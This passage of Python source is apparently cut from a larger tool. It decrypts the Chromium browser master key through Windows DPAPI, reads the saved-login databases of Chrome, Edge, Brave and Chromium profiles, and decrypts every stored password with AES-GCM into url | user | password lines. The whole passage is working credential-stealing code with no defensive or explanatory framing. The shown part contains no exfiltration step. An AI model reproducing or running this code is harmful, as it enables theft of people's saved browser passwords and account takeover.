        blob_in = DATA_BLOB(len(data), ctypes.cast(buf, ctypes.POINTER(ctypes.c_byte)))
        blob_out = DATA_BLOB()
        if not ctypes.windll.crypt32.CryptUnprotectData(
                ctypes.byref(blob_in), None, None, None, None, 0,
                ctypes.byref(blob_out)):
            raise OSError("DPAPI failed")
        out = ctypes.string_at(blob_out.pbData, blob_out.cbData)
        ctypes.windll.kernel32.LocalFree(blob_out.pbData)
        return out

    local = Path(os.environ.get("LOCALAPPDATA", ""))
    browsers = [
        ("Chrome", local / "Google" / "Chrome" / "User Data"),
        ("Edge", local / "Microsoft" / "Edge" / "User Data"),
        ("Brave", local / "BraveSoftware" / "Brave-Browser" / "User Data"),
        ("Chromium", local / "Chromium" / "User Data"),
    ]

    out = []
    for name, root in browsers:
        state = root / "Local State"
        if not state.is_file():
            continue
        try:
            meta = json.loads(state.read_text(encoding="utf-8"))
            raw = base64.b64decode(meta["os_crypt"]["encrypted_key"])
            if raw[:5] != b"DPAPI":
                out.append(f"[{name}] unexpected key wrapper")
                continue
            key = dpapi_decrypt(raw[5:])
        except Exception as e:
            out.append(f"[{name}] master key failed: {e}")
            continue

        for prof in root.iterdir() if root.is_dir() else []:
            db = prof / "Login Data"
            if not prof.is_dir() or not db.is_file():
                continue
            rows = []
            try:
                tmp = BASE_DIR / f"ld_{uuid.uuid4().hex}.db"
                ensure_base()
                try:
                    shutil.copy2(db, tmp)
                    src = tmp
                except OSError:
                    src = db
                try:
                    con = sqlite3.connect(f"file:{src.as_posix()}?mode=ro",
                                          uri=True)
                    rows = con.execute(
                        "SELECT origin_url, username_value, password_value "
                        "FROM logins").fetchall()
                    con.close()
                finally:
                    if src == tmp:
                        tmp.unlink(missing_ok=True)
            except Exception as e:
                out.append(f"[{name} - {prof.name}] read failed: {e}")
                continue

            if not rows:
                continue
            out.append(f"\n[{name} - {prof.name}]")
            for url, user, blob in rows:
                if not blob:
                    out.append(f"{url} | {user} | (no stored password)")
                    continue
                if blob[:3] not in (b"v10", b"v11"):
                    out.append(f"{url} | {user} | <unsupported format>")
                    continue
                try:
                    plain = AESGCM(key).decrypt(blob[3:15], blob[15:-16],
                                                blob[-16:])
                    out.append(f"{url} | {user} | "
                               f"{plain.decode('utf-8', 'replace')}")
                except Exception:
                    out.append(f"{url} | {user} | <decrypt failed>")

    return "\n".join(out) if out else "(no browser creds)"
